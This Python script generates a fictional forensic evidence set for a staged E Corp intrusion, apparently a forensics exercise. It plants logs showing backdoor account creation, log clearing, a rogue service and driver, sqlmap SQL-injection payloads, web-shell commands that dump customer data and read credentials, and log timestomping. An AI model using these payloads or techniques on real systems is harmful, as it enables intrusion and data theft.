"""Build EV03: logs from E Corp systems for the night of the DDoS / CS30 incident (14-15 Apr 2015) plus the
initial compromise of CS30 (02 Apr 2015). Windows: Security.evtx, System.evtx (CS30). Linux: ecorp-web01 apache2,
mysql, auth.log, syslog; perimeter firewall ecorp-fw01; CS30 text connection log. All data fictional."""
import datetime as dt, gzip, os, random, sys
import evtx_writer as W

OUT = sys.argv[1]
rnd = random.Random(1504)
UTC = lambda *a: dt.datetime(*a)
EDT = dt.timedelta(hours=-4)
loc = lambda t: t + EDT
CS30 = "CS30.ecorp.local"
ATTACKER = "203.0.113.22"          # fsociety egress (arcade)
COLBY = "198.51.100.84"
ELLIOT_SRC = "10.20.1.45"          # Allsafe SOC jump host (VPN)
SEC_GUID = "{54849625-5478-4994-A5BA-3E3B0328C30D}"
SID_SVC = "S-1-5-21-2015041402-1431217862-504031020-1107"
SID_EA = "S-1-5-21-3141500001-2718200002-1618000003-2245"
SID_NEW = "S-1-5-21-2015041402-1431217862-504031020-1131"
SID_ADM = "S-1-5-21-2015041402-1431217862-504031020-500"

# ================================================================== Windows Security.evtx (CS30)
F4624 = ["SubjectUserSid", "SubjectUserName", "SubjectDomainName", "SubjectLogonId", "TargetUserSid", "TargetUserName", "TargetDomainName",
         "TargetLogonId", "LogonType", "LogonProcessName", "AuthenticationPackageName", "WorkstationName", "LogonGuid", "TransmittedServices",
         "LmPackageName", "KeyLength", "ProcessId", "ProcessName", "IpAddress", "IpPort", "ImpersonationLevel"]
F4672 = ["SubjectUserSid", "SubjectUserName", "SubjectDomainName", "SubjectLogonId", "PrivilegeList"]
F4688 = ["SubjectUserSid", "SubjectUserName", "SubjectDomainName", "SubjectLogonId", "NewProcessId", "NewProcessName", "TokenElevationType", "ProcessId", "CommandLine"]
F4663 = ["SubjectUserSid", "SubjectUserName", "SubjectDomainName", "SubjectLogonId", "ObjectServer", "ObjectType", "ObjectName", "HandleId",
         "AccessList", "AccessMask", "ProcessId", "ProcessName", "ResourceAttributes"]
F4634 = ["TargetUserSid", "TargetUserName", "TargetDomainName", "TargetLogonId", "LogonType"]
F4720 = ["TargetUserName", "TargetDomainName", "TargetSid", "SubjectUserSid", "SubjectUserName", "SubjectDomainName", "SubjectLogonId", "PrivilegeList",
         "SamAccountName", "DisplayName", "UserPrincipalName", "HomeDirectory", "HomePath", "ScriptPath", "ProfilePath", "UserWorkstations", "PasswordLastSet",
         "AccountExpires", "PrimaryGroupId", "AllowedToDelegateTo", "OldUacValue", "NewUacValue", "UserAccountControl", "UserParameters", "SidHistory", "LogonHours"]
F4732 = ["MemberName", "MemberSid", "TargetUserName", "TargetDomainName", "TargetSid", "SubjectUserSid", "SubjectUserName", "SubjectDomainName", "SubjectLogonId", "PrivilegeList"]
TASK = {4624: 12544, 4625: 12544, 4634: 12545, 4672: 12548, 4688: 13312, 4663: 12800, 4720: 13824, 4732: 13826}
VER = {4624: 1, 4688: 1, 4663: 1}
sec = []


def sev(t, eid, fields, values, kw="0x8020000000000000"):
    vals = [(k, values.get(k, "-")) for k in fields]
    sec.append((t, lambda r, t=t, eid=eid, vals=vals: W.event("Microsoft-Windows-Security-Auditing", SEC_GUID, eid, 0, TASK[eid], 0, kw, t, r,
                                                              "Security", CS30, vals, pid=612, tid=rnd.choice((636, 4120, 2896)), version=VER.get(eid, 0))))


def logon(t, user, dom, sid, ltype, ip, lid, proc="C:\\Windows\\System32\\winlogon.exe" , ws="-", auth="Negotiate", lp="User32"):
    sev(t, 4624, F4624, {"SubjectUserSid": "S-1-5-18", "SubjectUserName": "CS30$", "SubjectDomainName": "ECORP", "SubjectLogonId": "0x3e7",
                        "TargetUserSid": sid, "TargetUserName": user, "TargetDomainName": dom, "TargetLogonId": lid, "LogonType": str(ltype),
                        "LogonProcessName": lp, "AuthenticationPackageName": auth, "WorkstationName": ws, "LogonGuid": "{00000000-0000-0000-0000-000000000000}",
                        "TransmittedServices": "-", "LmPackageName": "-", "KeyLength": "0", "ProcessId": "0x1f4", "ProcessName": proc,
                        "IpAddress": ip, "IpPort": str(rnd.randint(49200, 65000)) if ip != "-" else "-", "ImpersonationLevel": "%%1833"})


def admin_priv(t, user, dom, sid, lid):
    sev(t, 4672, F4672, {"SubjectUserSid": sid, "SubjectUserName": user, "SubjectDomainName": dom, "SubjectLogonId": lid,
                         "PrivilegeList": "SeSecurityPrivilege\n\t\t\tSeBackupPrivilege\n\t\t\tSeRestorePrivilege\n\t\t\tSeTakeOwnershipPrivilege\n\t\t\tSeDebugPrivilege\n\t\t\tSeSystemEnvironmentPrivilege\n\t\t\tSeLoadDriverPrivilege\n\t\t\tSeImpersonatePrivilege"})


def proc(t, user, dom, sid, lid, image, cmd, parent_pid="0x1b8"):
    sev(t, 4688, F4688, {"SubjectUserSid": sid, "SubjectUserName": user, "SubjectDomainName": dom, "SubjectLogonId": lid,
                         "NewProcessId": hex(rnd.randint(0x400, 0x2000)), "NewProcessName": image, "TokenElevationType": "%%1936",
                         "ProcessId": parent_pid, "CommandLine": cmd})


def objw(t, user, dom, sid, lid, path, image):
    sev(t, 4663, F4663, {"SubjectUserSid": sid, "SubjectUserName": user, "SubjectDomainName": dom, "SubjectLogonId": lid, "ObjectServer": "Security",
                         "ObjectType": "File", "ObjectName": path, "HandleId": hex(rnd.randint(0x100, 0x800)), "AccessList": "%%4417\n\t\t\t\t",
                         "AccessMask": "0x2", "ProcessId": hex(rnd.randint(0x400, 0x2000)), "ProcessName": image, "ResourceAttributes": "S:AI"})


# -- 02 Apr 2015: the log is cleared by the intruder (Security starts with 1102)
sec.append((UTC(2015, 4, 2, 11, 52, 14), lambda r: W.event("Microsoft-Windows-Eventlog", "{fc65ddd8-d6ef-4962-83d5-6e5cfe9ce148}", 1102, 4, 104, 0,
            "0x4020000000000000", UTC(2015, 4, 2, 11, 52, 14), r, "Security", CS30,
            ("LogFileCleared", {"xmlns": "http://manifests.microsoft.com/win/2004/08/windows/eventlog"},
             [("SubjectUserSid", {}, [], SID_SVC), ("SubjectUserName", {}, [], "svc_backup"), ("SubjectDomainName", {}, [], "ECORP"),
              ("SubjectLogonId", {}, [], "0x2c41e7")], None), pid=828, tid=2132, data_kind="UserData")))
L1 = "0x2c41e7"
t = UTC(2015, 4, 2, 11, 54, 2)
proc(t, "svc_backup", "ECORP", SID_SVC, L1, "C:\\Windows\\System32\\net.exe", "net  user ecorp_sync Sync!2015apr /add /comment:\"E Corp sync service\"")
sev(t + dt.timedelta(seconds=1), 4720, F4720, {"TargetUserName": "ecorp_sync", "TargetDomainName": "CS30", "TargetSid": SID_NEW, "SubjectUserSid": SID_SVC,
                                               "SubjectUserName": "svc_backup", "SubjectDomainName": "ECORP", "SubjectLogonId": L1, "SamAccountName": "ecorp_sync",
                                               "DisplayName": "%%1793", "UserPrincipalName": "-", "HomeDirectory": "%%1793", "HomePath": "%%1793", "ScriptPath": "%%1793",
                                               "ProfilePath": "%%1793", "UserWorkstations": "%%1793", "PasswordLastSet": "%%1794", "AccountExpires": "%%1794",
                                               "PrimaryGroupId": "513", "AllowedToDelegateTo": "-", "OldUacValue": "0x0", "NewUacValue": "0x15",
                                               "UserAccountControl": "\n\t\t%%2080\n\t\t%%2082\n\t\t%%2084", "UserParameters": "%%1793", "SidHistory": "-", "LogonHours": "%%1797"})
proc(t + dt.timedelta(seconds=9), "svc_backup", "ECORP", SID_SVC, L1, "C:\\Windows\\System32\\net.exe", "net  localgroup administrators ecorp_sync /add")
sev(t + dt.timedelta(seconds=10), 4732, F4732, {"MemberName": "-", "MemberSid": SID_NEW, "TargetUserName": "Administrators", "TargetDomainName": "Builtin",
                                                "TargetSid": "S-1-5-32-544", "SubjectUserSid": SID_SVC, "SubjectUserName": "svc_backup", "SubjectDomainName": "ECORP",
                                                "SubjectLogonId": L1, "PrivilegeList": "-"})
proc(t + dt.timedelta(seconds=40), "svc_backup", "ECORP", SID_SVC, L1, "C:\\Windows\\System32\\cmd.exe",
     "cmd.exe /c attrib +h +s C:\\ecorp\\fsociety & echo LEAVE ME HERE> C:\\ecorp\\fsociety\\readme.txt")
sev(t + dt.timedelta(minutes=3), 4634, F4634, {"TargetUserSid": SID_SVC, "TargetUserName": "svc_backup", "TargetDomainName": "ECORP", "TargetLogonId": L1, "LogonType": "10"})

# routine noise: service / network logons between 02 Apr and 15 Apr
for d in range(13):
    for k in range(rnd.randint(5, 9)):
        tt = UTC(2015, 4, 2, 13) + dt.timedelta(days=d, minutes=rnd.randint(0, 1400))
        who = rnd.choice([("svc_sql", "ECORP", "S-1-5-21-2015041402-1431217862-504031020-1104", 5, "-"),
                          ("CS30$", "ECORP", "S-1-5-18", 3, "10.31.7.10"), ("svc_monitor", "ECORP", "S-1-5-21-2015041402-1431217862-504031020-1110", 3, "10.31.7.12")])
        lid = hex(rnd.randint(0x100000, 0xffffff))
        logon(tt, who[0], who[1], who[2], who[3], who[4], lid, proc="C:\\Windows\\System32\\services.exe" if who[3] == 5 else "-",
              auth="Negotiate" if who[3] == 5 else "Kerberos", lp="Advapi  " if who[3] == 5 else "Kerberos")
        sev(tt + dt.timedelta(seconds=rnd.randint(1, 40)), 4634, F4634, {"TargetUserSid": who[2], "TargetUserName": who[0], "TargetDomainName": who[1],
                                                                          "TargetLogonId": lid, "LogonType": str(who[3])})

# -- 15 Apr 2015: Elliot (Allsafe) RDP session during the incident
LE = "0x3a90f21"
t0 = UTC(2015, 4, 15, 5, 42, 18)
logon(t0, "ealderson", "ALLSAFE", SID_EA, 10, ELLIOT_SRC, LE, ws="ASC-SOC-JMP01", lp="User32 ")
admin_priv(t0 + dt.timedelta(milliseconds=15), "ealderson", "ALLSAFE", SID_EA, LE)
E = lambda m, s=0: t0 + dt.timedelta(minutes=m, seconds=s)
steps = [
    (2, 10, "C:\\Windows\\System32\\Taskmgr.exe", "\"C:\\Windows\\system32\\taskmgr.exe\" /4"),
    (4, 2, "C:\\Windows\\System32\\cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\""),
    (4, 40, "C:\\Windows\\System32\\netstat.exe", "netstat  -anob"),
    (9, 15, "C:\\Windows\\System32\\sc.exe", "sc  query type= driver"),
    (21, 3, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c dir /a C:\\ecorp\\fsociety"),
    (22, 30, "C:\\Windows\\System32\\notepad.exe", "\"C:\\Windows\\system32\\notepad.exe\" C:\\ecorp\\fsociety\\readme.txt"),
    (35, 12, "C:\\Windows\\System32\\sc.exe", "sc  stop ecorpdiag"),
    (35, 40, "C:\\Windows\\System32\\sc.exe", "sc  delete ecorpdiag"),
    (38, 5, "C:\\Windows\\System32\\notepad.exe", "\"C:\\Windows\\system32\\notepad.exe\" C:\\ecorp\\logs\\cs30_conn.log"),
    (44, 51, "C:\\Windows\\System32\\notepad.exe", "\"C:\\Windows\\system32\\notepad.exe\" C:\\ecorp\\fsociety\\readme.txt"),
    (47, 20, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell  -nop -c \"(Get-Item C:\\ecorp\\logs\\cs30_conn.log).LastWriteTime='04/14/2015 22:10:00'\""),
    (48, 2, "C:\\Windows\\System32\\shutdown.exe", "shutdown  /r /t 30 /c \"Allsafe IR - rootkit removed\" /d p:4:1"),
]
for m, s, img, cmd in steps:
    proc(E(m, s), "ealderson", "ALLSAFE", SID_EA, LE, img, cmd, parent_pid="0x9f4")
objw(E(41, 33), "ealderson", "ALLSAFE", SID_EA, LE, "C:\\ecorp\\logs\\cs30_conn.log", "C:\\Windows\\System32\\notepad.exe")
objw(E(46, 2), "ealderson", "ALLSAFE", SID_EA, LE, "C:\\ecorp\\fsociety\\readme.txt", "C:\\Windows\\System32\\notepad.exe")
sev(E(48, 40), 4634, F4634, {"TargetUserSid": SID_EA, "TargetUserName": "ealderson", "TargetDomainName": "ALLSAFE", "TargetLogonId": LE, "LogonType": "10"})
os.makedirs(os.path.join(OUT, "CS30"), exist_ok=True)
W.write(os.path.join(OUT, "CS30", "Security.evtx"), sec)

# ================================================================== Windows System.evtx (CS30)
SCM = "{555908d1-a6d7-4695-8e1e-26931d2012f4}"
sysev = []


def scm(t, eid, data, level=4, kw="0x8080000000000000"):
    sysev.append((t, lambda r, t=t: W.event("Service Control Manager", SCM, eid, level, 0, 0, kw, t, r, "System", CS30, data, pid=588, tid=rnd.randint(600, 900))))


def plain(t, prov, guid, eid, level, data, kw="0x80000000000000", task=0):
    sysev.append((t, lambda r, t=t: W.event(prov, guid, eid, level, task, 0, kw, t, r, "System", CS30, data, pid=4, tid=rnd.randint(8, 400))))


for d in range(0, 14):
    tt = UTC(2015, 4, 1, 3, 0) + dt.timedelta(days=d, minutes=rnd.randint(0, 50))
    plain(tt, "EventLog", None, 6013, 4, [("", f"{86400 * (d + 9) + rnd.randint(0, 3000)}"), ("", "300"), ("", "Eastern Daylight Time")])
    scm(tt + dt.timedelta(minutes=rnd.randint(5, 60)), 7036, [("param1", "Windows Modules Installer"), ("param2", "running")])
scm(UTC(2015, 4, 2, 11, 49, 31), 7045, [("ServiceName", "ecorpdiag"), ("ImagePath", "\\SystemRoot\\System32\\drivers\\ecorpdiag.sys"),
                                        ("ServiceType", "kernel mode driver"), ("StartType", "system start"), ("AccountName", "")])
scm(UTC(2015, 4, 2, 11, 49, 40), 7045, [("ServiceName", "WinHelperSvc"), ("ImagePath", "C:\\ecorp\\fsociety\\svchost32.exe -k netsvcs"),
                                        ("ServiceType", "user mode service"), ("StartType", "auto start"), ("AccountName", "LocalSystem")])
scm(UTC(2015, 4, 2, 11, 49, 41), 7036, [("param1", "WinHelperSvc"), ("param2", "running")])
scm(UTC(2015, 4, 15, 4, 5, 12), 7031, [("param1", "WinHelperSvc"), ("param2", "1"), ("param3", "60000"), ("param4", "1"), ("param5", "Restart the service")], level=2)
scm(UTC(2015, 4, 15, 4, 6, 13), 7036, [("param1", "WinHelperSvc"), ("param2", "running")])
scm(UTC(2015, 4, 15, 6, 17, 13), 7036, [("param1", "WinHelperSvc"), ("param2", "stopped")])
plain(UTC(2015, 4, 15, 6, 30, 21), "User32", "{b0aa8734-56f7-41cc-b2f4-de228e98b3bc}", 1074, 4,
      [("param1", "C:\\Windows\\system32\\shutdown.exe (CS30)"), ("param2", "CS30"), ("param3", "Operating System: Recovery (Planned)"),
       ("param4", "0x80020001"), ("param5", "restart"), ("param6", "Allsafe IR - rootkit removed"), ("param7", "ALLSAFE\\ealderson")], kw="0x8080000000000000")
plain(UTC(2015, 4, 15, 6, 30, 52), "EventLog", None, 6006, 4, [])
plain(UTC(2015, 4, 15, 6, 31, 48), "EventLog", None, 6005, 4, [])
plain(UTC(2015, 4, 15, 6, 31, 48), "EventLog", None, 6009, 4, [("", "6.03."), ("", "9600"), ("", ""), ("", "Multiprocessor Free"), ("", "0")])
W.write(os.path.join(OUT, "CS30", "System.evtx"), sysev)

# CS30 text connection log (edited by Elliot - one line points at Colby, file timestomped)
conn = []
for k in range(60):
    tt = loc(UTC(2015, 4, 14, 22, 0)) + dt.timedelta(minutes=k * 3 + rnd.randint(0, 2))
    conn.append((tt, f"OUTBOUND 10.31.7.30:{rnd.randint(49200, 65000)} -> 10.31.7.10:1433 ESTABLISHED (sqlservr.exe)"))
conn.append((loc(UTC(2015, 4, 15, 5, 58, 3)), f"OUTBOUND 10.31.7.30:49822 -> {COLBY}:443 ESTABLISHED (svchost32.exe)"))
conn.append((loc(UTC(2015, 4, 15, 4, 6, 20)), f"OUTBOUND 10.31.7.30:49711 -> {COLBY}:443 SYN_SENT (svchost32.exe)"))
with open(os.path.join(OUT, "CS30", "cs30_conn.log"), "w", newline="\r\n") as f:
    f.write("# CS30 connection monitor (ecorp netmon agent 2.1) - local time EDT\n")
    for tt, l in sorted(conn):
        f.write(f"{tt:%Y-%m-%d %H:%M:%S} {l}\n")

# ================================================================== ecorp-fw01 (perimeter iptables log, local EDT)
fw = []
for k in range(220):
    tt = UTC(2015, 4, 15, 2, 0) + dt.timedelta(seconds=rnd.randint(0, 5 * 3600))
    src = f"10.31.{rnd.choice((7, 8))}.{rnd.randint(10, 60)}"
    fw.append((tt, f"[FW-OUT-ACCEPT] IN=eth1 OUT=eth0 SRC={src} DST=198.51.100.{rnd.choice([x for x in range(1, 251) if x != 84])} LEN=60 TOS=0x00 PREC=0x00 TTL=127 ID={rnd.randint(1, 65000)} DF PROTO=TCP SPT={rnd.randint(49200, 65000)} DPT={rnd.choice((80, 443, 443, 53))} WINDOW=8192 RES=0x00 SYN URGP=0"))
for tt, sp in ((UTC(2015, 4, 15, 4, 6, 20), 49711), (UTC(2015, 4, 15, 5, 58, 3), 49822)):
    fw.append((tt, f"[FW-OUT-ACCEPT] IN=eth1 OUT=eth0 SRC=10.31.7.30 DST={ATTACKER} LEN=52 TOS=0x00 PREC=0x00 TTL=127 ID={rnd.randint(1, 65000)} DF PROTO=TCP SPT={sp} DPT=443 WINDOW=8192 RES=0x00 SYN URGP=0"))
for k in range(400):
    tt = UTC(2015, 4, 15, 3, 55) + dt.timedelta(seconds=rnd.randint(0, 45 * 60))
    fw.append((tt, f"[FW-IN-SYN-LIMIT] IN=eth0 OUT= MAC=00:16:3e:aa:01:01:00:1b:21:3a:4c:5d:08:00 SRC={rnd.randint(11, 223)}.{rnd.randint(0, 255)}.{rnd.randint(0, 255)}.{rnd.randint(1, 254)} DST=192.0.2.40 LEN=60 TOS=0x00 PREC=0x00 TTL={rnd.randint(40, 120)} ID={rnd.randint(1, 65000)} PROTO=TCP SPT={rnd.randint(1024, 65000)} DPT=80 WINDOW=29200 RES=0x00 SYN URGP=0"))
os.makedirs(os.path.join(OUT, "ecorp-fw01"), exist_ok=True)
with open(os.path.join(OUT, "ecorp-fw01", "kern.log"), "w", newline="\n") as f:
    for tt, l in sorted(fw):
        lt = loc(tt)
        f.write(f"{lt:%b %d %H:%M:%S} ecorp-fw01 kernel: [{(tt - UTC(2015, 3, 1)).total_seconds():12.6f}] {l}\n")

# ================================================================== ecorp-web01 (Ubuntu 14.04, Apache 2.4.7, MySQL 5.5)
WEB = os.path.join(OUT, "ecorp-web01", "var", "log")
for sub in ("apache2", "mysql"):
    os.makedirs(os.path.join(WEB, sub), exist_ok=True)
UAS = ["Mozilla/5.0 (Windows NT 6.1; WOW64; rv:37.0) Gecko/20100101 Firefox/37.0", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_3) AppleWebKit/600.5.17 (KHTML, like Gecko) Version/8.0.5 Safari/600.5.17",
       "Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/42.0.2311.90 Safari/537.36", "Mozilla/5.0 (iPhone; CPU iPhone OS 8_3 like Mac OS X) AppleWebKit/600.1.4 (KHTML, like Gecko) Version/8.0 Mobile/12F70 Safari/600.1.4",
       "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"]
PAGES = ["/", "/investors/", "/investors/annual-report-2014", "/careers", "/products/ecoin", "/css/main.css", "/js/app.min.js", "/img/logo.png", "/news/2015/04/q1-results", "/contact"]
acc, err, gen = [], [], []
apfmt = lambda tt, ip, req, st, sz, ref, ua: f'{ip} - - [{loc(tt):%d/%b/%Y:%H:%M:%S} -0400] "{req}" {st} {sz} "{ref}" "{ua}"'
for k in range(900):                                         # normal day traffic
    tt = UTC(2015, 4, 14, 16) + dt.timedelta(seconds=rnd.randint(0, 12 * 3600))
    ip = f"{rnd.choice((24, 66, 71, 98, 108, 173, 208))}.{rnd.randint(0, 255)}.{rnd.randint(0, 255)}.{rnd.randint(1, 254)}"
    pg = rnd.choice(PAGES)
    acc.append((tt, apfmt(tt, ip, f"GET {pg} HTTP/1.1", 200, rnd.randint(800, 48000), "-" if pg == "/" else "https://www.e-corp-usa.com/", rnd.choice(UAS))))
bots = [f"{rnd.randint(11, 223)}.{rnd.randint(0, 255)}.{rnd.randint(0, 255)}.{rnd.randint(1, 254)}" for _ in range(412)]
ddos_ua = ["Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)", "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:31.0) Gecko/20100101 Firefox/31.0", "-"]
for k in range(5200):                                        # DDoS 23:55 - 00:40 EDT
    tt = UTC(2015, 4, 15, 3, 55) + dt.timedelta(seconds=rnd.betavariate(2, 3) * 45 * 60)
    st = 503 if rnd.random() < 0.62 else 200
    acc.append((tt, apfmt(tt, rnd.choice(bots), f"GET /?{rnd.getrandbits(32):x}={rnd.getrandbits(24):x} HTTP/1.1", st, 0 if st == 503 else 18211, "-", rnd.choice(ddos_ua))))
SQLMAP = "sqlmap/1.0-dev-nongit-20150414 (http://sqlmap.org)"
probes = ["q=annual", "q=annual%27", "q=annual%27%20AND%201%3D1%20AND%20%27a%27%3D%27a", "q=annual%27%20AND%201%3D2%20AND%20%27a%27%3D%27a",
          "q=annual%27%20ORDER%20BY%2010--%20-", "q=annual%27%20ORDER%20BY%205--%20-",
          "q=annual%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CCONCAT(0x716a7a7071%2Cversion()%2C0x71706b7a71)--%20-",
          "q=annual%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CCONCAT(0x716a7a7071%2Cschema_name%2C0x71706b7a71)%20FROM%20INFORMATION_SCHEMA.SCHEMATA--%20-",
          "q=annual%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CCONCAT(0x716a7a7071%2Ctable_name%2C0x71706b7a71)%20FROM%20INFORMATION_SCHEMA.TABLES%20WHERE%20table_schema%3D0x65636f72705f6972--%20-",
          "q=annual%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CCONCAT(0x716a7a7071%2Cusername%2C0x3a%2Cpassword%2C0x71706b7a71)%20FROM%20ecorp_ir.admin_users--%20-",
          "q=annual%27%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL%2CNULL%2CCONCAT(0x716a7a7071%2Ccount(*)%2C0x71706b7a71)%20FROM%20ecorp_ir.customer_accounts--%20-"]
sq_t = UTC(2015, 4, 15, 4, 11, 2)
sql_queries = {
    0: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual%' ORDER BY published DESC",
    1: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual'%' ORDER BY published DESC",
    6: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x716a7a7071,version(),0x71706b7a71)-- -%' ORDER BY published DESC",
    7: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x716a7a7071,schema_name,0x71706b7a71) FROM INFORMATION_SCHEMA.SCHEMATA-- -%' ORDER BY published DESC",
    8: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x716a7a7071,table_name,0x71706b7a71) FROM INFORMATION_SCHEMA.TABLES WHERE table_schema=0x65636f72705f6972-- -%' ORDER BY published DESC",
    9: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x716a7a7071,username,0x3a,password,0x71706b7a71) FROM ecorp_ir.admin_users-- -%' ORDER BY published DESC",
    10: "SELECT id,title,url,summary,published FROM ir_documents WHERE title LIKE '%annual' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x716a7a7071,count(*),0x71706b7a71) FROM ecorp_ir.customer_accounts-- -%' ORDER BY published DESC",
}
for i, pr in enumerate(probes):
    for rep in range(3 if i in (2, 3) else 1):
        tt = sq_t + dt.timedelta(seconds=i * 7 + rep * 2)
        st = 500 if i == 1 else 200
        acc.append((tt, apfmt(tt, ATTACKER, f"GET /investors/search.php?{pr} HTTP/1.1", st, 4211 + i * 13, "-", SQLMAP)))
        if i == 1:
            err.append((tt, f"[{loc(tt):%a %b %d %H:%M:%S}.{rnd.randint(100000, 999999)} 2015] [:error] [pid {rnd.randint(1000, 3000)}] [client {ATTACKER}:{rnd.randint(40000, 60000)}] PHP Warning:  mysql_fetch_assoc() expects parameter 1 to be resource, boolean given in /var/www/ecorp/investors/search.php on line 41"))
            err.append((tt, f"[{loc(tt):%a %b %d %H:%M:%S}.{rnd.randint(100000, 999999)} 2015] [:error] [pid {rnd.randint(1000, 3000)}] [client {ATTACKER}:{rnd.randint(40000, 60000)}] PHP Notice:  You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''%' ORDER BY published DESC' at line 1 in /var/www/ecorp/investors/search.php on line 39"))
        if i in sql_queries and rep == 0:
            gen.append((tt + dt.timedelta(milliseconds=30), "Query", sql_queries[i]))
# admin login with cracked creds, upload of webshell, commands
FF = "Mozilla/5.0 (Windows NT 6.3; WOW64; rv:37.0) Gecko/20100101 Firefox/37.0"
seq = [((4, 19, 40), "GET /admin/login.php HTTP/1.1", 200, 2311, "-"),
       ((4, 19, 58), "POST /admin/login.php HTTP/1.1", 302, 0, "https://www.e-corp-usa.com/admin/login.php"),
       ((4, 20, 1), "GET /admin/dashboard.php HTTP/1.1", 200, 9120, "https://www.e-corp-usa.com/admin/login.php"),
       ((4, 21, 30), "GET /admin/media.php HTTP/1.1", 200, 5120, "https://www.e-corp-usa.com/admin/dashboard.php"),
       ((4, 22, 12), "POST /admin/upload.php HTTP/1.1", 200, 188, "https://www.e-corp-usa.com/admin/media.php"),
       ((4, 22, 30), "GET /uploads/2015/04/ir_banner.php?c=id HTTP/1.1", 200, 54, "-"),
       ((4, 22, 41), "GET /uploads/2015/04/ir_banner.php?c=uname%20-a HTTP/1.1", 200, 102, "-"),
       ((4, 23, 2), "GET /uploads/2015/04/ir_banner.php?c=cat%20/var/www/ecorp/config/db.php HTTP/1.1", 200, 412, "-"),
       ((4, 24, 15), "GET /uploads/2015/04/ir_banner.php?c=mysqldump%20-uecorp_web%20-p%27Ir2015%21web%27%20ecorp_ir%20customer_accounts%20%7C%20gzip%20%3E%20/tmp/.ca.gz HTTP/1.1", 200, 0, "-"),
       ((4, 26, 40), "GET /uploads/2015/04/ir_banner.php?c=cat%20/home/deploy/.ssh/notes.txt HTTP/1.1", 200, 96, "-"),
       ((4, 27, 5), "GET /uploads/2015/04/ir_banner.php?c=ls%20-la%20/tmp HTTP/1.1", 200, 377, "-")]
for (h, m, s), req, st, sz, ref in seq:
    tt = UTC(2015, 4, 15, h, m, s)
    acc.append((tt, apfmt(tt, ATTACKER, req, st, sz, ref, FF if "admin" in req else "curl/7.42.1")))
gen.append((UTC(2015, 4, 15, 4, 19, 58, 200000), "Query", "SELECT id,username,role FROM admin_users WHERE username='ir_admin' AND password=MD5('Spring2015!') LIMIT 1"))
gen.append((UTC(2015, 4, 15, 4, 22, 12, 400000), "Query", "INSERT INTO media (filename,path,uploaded_by,uploaded_at) VALUES ('ir_banner.php','/uploads/2015/04/ir_banner.php',3,NOW())"))
gen.append((UTC(2015, 4, 15, 4, 24, 15, 500000), "Connect", "ecorp_web@localhost on ecorp_ir"))
gen.append((UTC(2015, 4, 15, 4, 24, 15, 510000), "Query", "/*!40100 SET @@SQL_MODE='' */"))
gen.append((UTC(2015, 4, 15, 4, 24, 15, 600000), "Query", "SHOW CREATE TABLE `customer_accounts`"))
gen.append((UTC(2015, 4, 15, 4, 24, 15, 700000), "Query", "SELECT /*!40001 SQL_NO_CACHE */ * FROM `customer_accounts`"))
gen.append((UTC(2015, 4, 15, 4, 24, 19, 100000), "Quit", ""))
for k in range(120):                                         # normal application queries
    tt = UTC(2015, 4, 14, 22) + dt.timedelta(seconds=rnd.randint(0, 7 * 3600))
    gen.append((tt, "Query", rnd.choice(["SELECT id,title,url,summary,published FROM ir_documents ORDER BY published DESC LIMIT 10",
                                         "SELECT body FROM news WHERE slug='q1-results' LIMIT 1", "SELECT COUNT(*) FROM careers WHERE open=1"])))
with open(os.path.join(WEB, "apache2", "access.log"), "w", newline="\n") as f:
    f.writelines(l + "\n" for _, l in sorted(acc))
for k in range(30):
    tt = UTC(2015, 4, 15, 3, 58) + dt.timedelta(seconds=rnd.randint(0, 40 * 60))
    err.append((tt, f"[{loc(tt):%a %b %d %H:%M:%S}.{rnd.randint(100000, 999999)} 2015] [mpm_prefork:error] [pid 1022] AH00161: server reached MaxRequestWorkers setting, consider raising the MaxRequestWorkers setting"))
with open(os.path.join(WEB, "apache2", "error.log"), "w", newline="\n") as f:
    f.writelines(l + "\n" for _, l in sorted(err))
with open(os.path.join(WEB, "mysql", "mysql.log"), "w", newline="\n") as f:
    f.write("/usr/sbin/mysqld, Version: 5.5.41-0ubuntu0.14.04.1-log ((Ubuntu)). started with:\nTcp port: 3306  Unix socket: /var/run/mysqld/mysqld.sock\nTime                 Id Command    Argument\n")
    last = None
    for tt, cmd, arg in sorted(gen):
        lt = loc(tt)
        stamp = f"{lt:%y%m%d %H:%M:%S}".replace(" 0", "  ", 1) if lt.strftime("%y%m%d %H:%M:%S") != last else ""
        last = lt.strftime("%y%m%d %H:%M:%S")
        cid = 4471 if "mysqldump" in arg or cmd in ("Connect", "Quit") or "SQL_NO_CACHE" in arg or "SHOW CREATE" in arg or "SQL_MODE" in arg else rnd.randint(3000, 4400)
        f.write(f"{stamp:<20} {cid:>5} {cmd:<10} {arg}\n")
merr = [f"{loc(UTC(2015, 4, 15, 4, 2, 11 + k)):%y%m%d %H:%M:%S} [Warning] Aborted connection {3900 + k} to db: 'ecorp_ir' user: 'ecorp_web' host: 'localhost' (Got an error reading communication packets)" for k in range(12)]
